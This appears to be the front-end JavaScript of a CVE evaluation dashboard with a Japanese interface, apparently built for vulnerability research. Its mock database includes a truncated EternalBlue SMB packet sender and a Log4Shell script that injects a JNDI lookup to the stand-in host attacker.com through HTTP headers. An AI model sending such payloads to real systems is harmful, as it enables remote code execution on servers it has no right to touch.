// Mock Database for Offline Evaluation
const mockDatabase = {
    "CVE-2017-0144": {
        "cve_details": {
            "cve_id": "CVE-2017-0144",
            "published": "2017-03-16",
            "last_modified": "2020-08-25",
            "description": "The SMBv1 server in Microsoft Windows Vista SP2; Windows Server 2008 SP2 and R2 SP1; Windows 7 SP1; Windows 8.1; Windows Server 2012 Gold and R2; Windows 10 1507, 1511, 1607; and Windows Server 2016 allows remote attackers to execute arbitrary code via crafted packets, aka \"Windows SMB Remote Code Execution Vulnerability\" or \"EternalBlue\"."
        },
        "best_exploit": {
            "id": "42315",
            "title": "Microsoft Windows - 'EternalBlue' SMB Remote Code Execution (MS17-010)",
            "file": "exploits/windows/remote/42315.py",
            "url": "https://www.exploit-db.com/exploits/42315"
        },
        "exploit_code": `# EternalBlue SMBv1 RCE Exploit (CVE-2017-0144)
import socket
import sys

# Exploit payloads and parameters
target_ip = "192.168.1.100"
port = 445

print(f"[*] Target IP: {target_ip}")
print("[*] Creating crafted SMBv1 negotiate and transaction packets...")

negotiate_packet = b'\\x00\\x00\\x00\\x85\\xffSMB\\x72\\x00\\x00\\x00\\x00\\x18\\x53\\xc8...'
# Sending exploit payload to trigger buffer overflow in srv.sys heap...
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target_ip, port))
    s.send(negotiate_packet)
    print("[+] Packet sent. Target buffer overflow triggered.")
except Exception as e:
    print(f"[-] Exploit connection failed: {e}")`,
        "evaluation": {
            "attack_surface": "SMBv1 Protocol (TCP Port 445). Accessible remotely via the network without authentication.",
            "payload_structure": "Crafted SMBv1 packets containing specifically malformed transaction packets (e.g. Transaction2) designed to cause a buffer overflow in the SRV.SYS driver heap memory allocation.",
            "prerequisites": "The target Windows system must have SMBv1 protocol enabled and port 445 open in the firewall. No user authentication required."
        },
        "recommendations": [
            {
                "cve_id": "CVE-2017-0143",
                "similarity_score": 0.8950,
                "description": "Microsoft Windows SMBv1 Remote Code Execution vulnerability related to MS17-010."
            },
            {
                "cve_id": "CVE-2017-0145",
                "similarity_score": 0.8210,
                "description": "Microsoft Windows SMBv1 RCE (MS17-010) transaction processing vulnerability."
            },
            {
                "cve_id": "CVE-2019-0708",
                "similarity_score": 0.7650,
                "description": "BlueKeep: Remote Desktop Services Remote Code Execution vulnerability in Windows."
            }
        ]
    },
    "CVE-2021-44228": {
        "cve_details": {
            "cve_id": "CVE-2021-44228",
            "published": "2021-12-10",
            "last_modified": "2022-01-18",
            "description": "Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.15.0) JNDI features used in configuration, log messages, and parameters do not protect against attacker controlled LDAP and other JNDI related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled."
        },
        "best_exploit": {
            "id": "50592",
            "title": "Apache Log4j2 - Remote Code Execution (Log4Shell)",
            "file": "exploits/multiple/remote/50592.py",
            "url": "https://www.exploit-db.com/exploits/50592"
        },
        "exploit_code": `# Log4Shell CVE-2021-44228 exploit execution sample
import requests
import sys

target_url = "http://192.168.1.50:8080/"
ldap_server = "ldap://attacker.com:1389/Exploit"

payload = "\${jndi:" + ldap_server + "}"
print(f"[*] Attacking Log4Shell target: {target_url}")
print(f"[*] Injecting LDAP lookup payload: {payload}")

# Triggering Log4Shell via HTTP headers
headers = {
    "User-Agent": payload,
    "X-Api-Version": payload
}

try:
    response = requests.get(target_url, headers=headers, timeout=10)
    print(f"[+] Request sent. HTTP Response status code: {response.status_code}")
except Exception as e:
    print(f"[-] Connection failed: {e}")`,
        "evaluation": {
            "attack_surface": "Any user-controlled input field that is logged by Log4j2 (such as HTTP headers, query parameters, form fields, log-in inputs).",
            "payload_structure": "JNDI lookup format injection payload: \${jndi:ldap://[attacker_ip]:[port]/[class_name]} or other lookup protocols (RMI, DNS, NIS).",
            "prerequisites": "Message lookup substitution must be enabled in the Log4j2 configuration. The application must log user inputs using the vulnerable Log4j2 library."
        },
        "recommendations": [
            {
                "cve_id": "CVE-2021-45046",
                "similarity_score": 0.9120,
                "description": "Apache Log4j2 thread context lookup vulnerability allowing context escape."
            },
            {
                "cve_id": "CVE-2021-45105",
                "similarity_score": 0.8140,
                "description": "Apache Log4j2 infinite recursion lookup denial of service vulnerability."
            },
            {
                "cve_id": "CVE-2021-44832",
                "similarity_score": 0.7420,
                "description": "Apache Log4j2 JDBC Appender RCE via JNDI configuration manipulation."
            }
        ]
    }
};

// Application State
let liveMode = false;
let lastSearchedCve = "";
let lastSearchedProduct = "";
const isLocalFile = window.location.protocol === "file:";
const BACKEND_URL = isLocalFile ? "http://127.0.0.1:8000/api/evaluate" : "/api/evaluate";

// DOM Elements
const btnModeMock = document.getElementById("btn-mode-mock");
const btnModeLive = document.getElementById("btn-mode-live");
const statusIndicator = document.getElementById("connection-status");
const searchForm = document.getElementById("search-form");
const inputCve = document.getElementById("input-cve");
const inputProduct = document.getElementById("input-product");
const btnSearch = document.getElementById("btn-search");
const loadingIndicator = document.getElementById("loading");
const errorBox = document.getElementById("error-message");
const dashboardGrid = document.getElementById("dashboard");
const btnForceReload = document.getElementById("btn-force-reload");

// Detail output elements
const valCveId = document.getElementById("cve-id-val");
const valCvePublished = document.getElementById("cve-published-val");
const valCveModified = document.getElementById("cve-modified-val");
const badgeCveSeverity = document.getElementById("cve-severity-badge");
const valCveDesc = document.getElementById("cve-desc-val");

const valAiSurface = document.getElementById("ai-surface-val");
const valAiPayload = document.getElementById("ai-payload-val");
const valAiPrereq = document.getElementById("ai-prereq-val");

const valExpId = document.getElementById("exp-id-val");
const valExpTitle = document.getElementById("exp-title-val");
const valExpFile = document.getElementById("exp-file-val");
const linkExpUrl = document.getElementById("exp-url-link");
const valExpCode = document.getElementById("exp-code-val");

const btnCopyCode = document.getElementById("btn-copy-code");
const listRecommendations = document.getElementById("recommendations-list");

// Mode Switching Handler
btnModeMock.addEventListener("click", () => {
    liveMode = false;
    btnModeMock.classList.add("active");
    btnModeLive.classList.remove("active");
    statusIndicator.innerText = "Offline";
    statusIndicator.className = "status-indicator status-offline";
    hideError();
});

btnModeLive.addEventListener("click", async () => {
    liveMode = true;
    btnModeLive.classList.add("active");
    btnModeMock.classList.remove("active");
    statusIndicator.innerText = "Connecting...";
    statusIndicator.className = "status-indicator";
    hideError();
    
    // Quick server ping
    const isOnline = await checkBackendStatus();
    if (isOnline) {
        statusIndicator.innerText = "Online";
        statusIndicator.className = "status-indicator status-online";
    } else {
        statusIndicator.innerText = "Offline";
        statusIndicator.className = "status-indicator status-offline";
        showError("警告: API サーバーが起動していないか、通信できません。Mock Mode に戻るか、サーバーを起動してください。");
        // Fall back
        liveMode = false;
        btnModeMock.classList.add("active");
        btnModeLive.classList.remove("active");
    }
});

// Check Server Status Helper
async function checkBackendStatus() {
    try {
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), 2000);
        const url = isLocalFile ? "http://127.0.0.1:8000/api/evaluate?cve=ping" : "/api/evaluate?cve=ping";
        const response = await fetch(url, { 
            method: "GET", 
            signal: controller.signal 
        });
        clearTimeout(timeoutId);
        return response.ok;
    } catch (e) {
        return false;
    }
}

// Search Trigger Helper
async function triggerSearch(force = false) {
    const cve = inputCve.value.trim().toUpperCase();
    const product = inputProduct.value.trim();

    if (!cve) return;

    // Track state to prevent desync
    lastSearchedCve = cve;
    lastSearchedProduct = product;

    // Update browser URL query string
    try {
        const newUrl = new URL(window.location.href);
        newUrl.searchParams.set("cve", cve);
        if (product) {
            newUrl.searchParams.set("product", product);
        } else {
            newUrl.searchParams.delete("product");
        }
        window.history.pushState({ path: newUrl.href }, "", newUrl.href);
    } catch (err) {
        console.warn("Could not update history state:", err);
    }

    hideError();
    showLoading(true);
    dashboardGrid.classList.add("hidden");

    if (liveMode) {
        // Query Live API
        try {
            let url = `${BACKEND_URL}?cve=${encodeURIComponent(cve)}${product ? `&product=${encodeURIComponent(product)}` : ''}`;
            if (force) {
                url += "&force=true";
            }
            const response = await fetch(url);
            if (!response.ok) {
                const errData = await response.json().catch(() => ({}));
                throw new Error(errData.error || `HTTP Error ${response.status}`);
            }
            const data = await response.json();
            renderDashboard(data);
        } catch (err) {
            showError(`評価取得に失敗しました: ${err.message}`);
        } finally {
            showLoading(false);
        }
    } else {
        // Query Mock DB
        setTimeout(() => {
            showLoading(false);
            if (mockDatabase[cve]) {
                renderDashboard(mockDatabase[cve]);
            } else {
                showError(`エラー: ${cve} のモックデータは pre-load されていません。 'CVE-2017-0144' または 'CVE-2021-44228' を検索してください。 (Live Mode では任意の CVE が評価可能です)`);
            }
        }, 300); // Small delay to simulate evaluation
    }
}

// Search Submission Handler
searchForm.addEventListener("submit", (e) => {
    e.preventDefault();
    triggerSearch(false);
});

// Force Re-evaluate Handler
btnForceReload.addEventListener("click", () => {
    // Populate form fields with the last successfully searched inputs to ensure sync
    if (lastSearchedCve) {
        inputCve.value = lastSearchedCve;
        inputProduct.value = lastSearchedProduct;
    }
    triggerSearch(true);
});

// Clipboard Helper
btnCopyCode.addEventListener("click", () => {
    const textToCopy = valExpCode.innerText;
    navigator.clipboard.writeText(textToCopy)
        .then(() => {
            const origText = btnCopyCode.innerText;
            btnCopyCode.innerText = "コピー完了!";
            btnCopyCode.style.backgroundColor = "#e8f5e9";
            setTimeout(() => {
                btnCopyCode.innerText = origText;
                btnCopyCode.style.backgroundColor = "";
            }, 1500);
        })
        .catch(err => {
            console.error("Failed to copy code: ", err);
        });
});

// UI Rendering Logic
function renderDashboard(data) {
    const cve = data.cve_details || {};
    const exp = data.best_exploit || {};
    const evalData = data.evaluation || {};
    const recs = data.recommendations || [];

    // 1. CVE details
    valCveId.innerText = cve.cve_id || "N/A";
    valCvePublished.innerText = cve.published ? formatDate(cve.published) : "N/A";
    valCveModified.innerText = cve.last_modified ? formatDate(cve.last_modified) : "N/A";
    valCveDesc.innerText = cve.description || "No description.";

    // Estimate Severity Badge
    updateSeverity(cve.description || "");

    // 2. AI evaluation
    valAiSurface.innerText = evalData.attack_surface || "N/A";
    valAiPayload.innerText = evalData.payload_structure || "N/A";
    valAiPrereq.innerText = evalData.prerequisites || "N/A";

    // 3. Exploit details
    if (Object.keys(exp).length > 0) {
        valExpId.innerText = exp.id || "N/A";
        valExpTitle.innerText = exp.title || "N/A";
        valExpFile.innerText = exp.file || "N/A";
        if (exp.url) {
            linkExpUrl.href = exp.url;
            linkExpUrl.classList.remove("hidden");
        } else {
            linkExpUrl.classList.add("hidden");
        }
        valExpCode.innerText = data.exploit_code || "No exploit content available.";
    } else {
        valExpId.innerText = "N/A";
        valExpTitle.innerText = "No matching exploit found.";
        valExpFile.innerText = "N/A";
        linkExpUrl.classList.add("hidden");
        valExpCode.innerText = "No exploit content available.";
    }

    // 4. Recommendations
    listRecommendations.innerHTML = "";
    if (recs && recs.length > 0) {
        recs.forEach(rec => {
            const tr = document.createElement("tr");
            tr.addEventListener("click", () => {
                inputCve.value = rec.cve_id;
                searchForm.dispatchEvent(new Event("submit"));
            });

            const tdCve = document.createElement("td");
            tdCve.className = "cve-col font-mono";
            tdCve.innerText = rec.cve_id;

            const tdScore = document.createElement("td");
            tdScore.innerText = Number(rec.similarity_score).toFixed(4);

            const tdDesc = document.createElement("td");
            tdDesc.innerText = rec.description ? (rec.description.substring(0, 75) + "...") : "説明なし";

            const tdLink = document.createElement("td");
            const aLink = document.createElement("a");
            aLink.href = `https://nvd.nist.gov/vuln/detail/${rec.cve_id}`;
            aLink.target = "_blank";
            aLink.rel = "noopener";
            aLink.innerText = "NVD 🔗";
            aLink.className = "nvd-link";
            aLink.addEventListener("click", (e) => {
                e.stopPropagation();
            });
            tdLink.appendChild(aLink);

            tr.appendChild(tdCve);
            tr.appendChild(tdScore);
            tr.appendChild(tdDesc);
            tr.appendChild(tdLink);
            listRecommendations.appendChild(tr);
        });
    } else {
        const tr = document.createElement("tr");
        const td = document.createElement("td");
        td.colSpan = 4;
        td.className = "text-center";
        td.innerText = "類似の脆弱性が見つかりませんでした。";
        tr.appendChild(td);
        listRecommendations.appendChild(tr);
    }

    dashboardGrid.classList.remove("hidden");
}

// Helpers
function updateSeverity(description) {
    const desc = description.toLowerCase();
    let severity = "info";
    let badgeText = "Info";

    if (desc.includes("remote code execution") || desc.includes("arbitrary code") || desc.includes("execute arbitrary code")) {
        severity = "critical";
        badgeText = "Critical";
    } else if (desc.includes("overflow") || desc.includes("injection") || desc.includes("privilege")) {
        severity = "high";
        badgeText = "High";
    } else if (desc.includes("denial of service") || desc.includes("dos") || desc.includes("bypass")) {
        severity = "medium";
        badgeText = "Medium";
    } else if (desc.includes("cross-site") || desc.includes("xss") || desc.includes("disclosure")) {
        severity = "low";
        badgeText = "Low";
    }

    badgeCveSeverity.innerText = badgeText;
    badgeCveSeverity.className = `badge badge-${severity}`;
}

function showLoading(show) {
    if (show) {
        loadingIndicator.classList.remove("hidden");
        btnForceReload.disabled = true;
        btnSearch.disabled = true;
        inputCve.disabled = true;
        inputProduct.disabled = true;
    } else {
        loadingIndicator.classList.add("hidden");
        btnForceReload.disabled = false;
        btnSearch.disabled = false;
        inputCve.disabled = false;
        inputProduct.disabled = false;
    }
}

function showError(msg) {
    errorBox.innerText = msg;
    errorBox.classList.remove("hidden");
}

function hideError() {
    errorBox.classList.add("hidden");
}

function formatDate(isoString) {
    try {
        const date = new Date(isoString);
        return date.toLocaleDateString("ja-JP", {
            year: "numeric",
            month: "2-digit",
            day: "2-digit"
        });
    } catch (e) {
        return isoString;
    }
}

// Auto-detect server status on page load
async function autoDetectStatus() {
    const isOnline = await checkBackendStatus();
    if (isOnline) {
        liveMode = true;
        btnModeLive.classList.add("active");
        btnModeMock.classList.remove("active");
        statusIndicator.innerText = "Online";
        statusIndicator.className = "status-indicator status-online";
    } else {
        liveMode = false;
        btnModeMock.classList.add("active");
        btnModeLive.classList.remove("active");
        statusIndicator.innerText = "Offline";
        statusIndicator.className = "status-indicator status-offline";
    }

    // Auto-search if cve parameter exists in query string
    try {
        const urlParams = new URLSearchParams(window.location.search);
        const paramCve = urlParams.get("cve");
        const paramProduct = urlParams.get("product");
        
        if (paramCve) {
            inputCve.value = paramCve.trim().toUpperCase();
            if (paramProduct) {
                inputProduct.value = paramProduct.trim();
            }
            
            // Trigger submit after a small timeout to let the UI settle
            setTimeout(() => {
                searchForm.dispatchEvent(new Event("submit"));
            }, 150);
        }
    } catch (err) {
        console.warn("Could not execute auto-search on load:", err);
    }
}

if (document.readyState === "loading") {
    window.addEventListener("DOMContentLoaded", autoDetectStatus);
} else {
    autoDetectStatus();
}
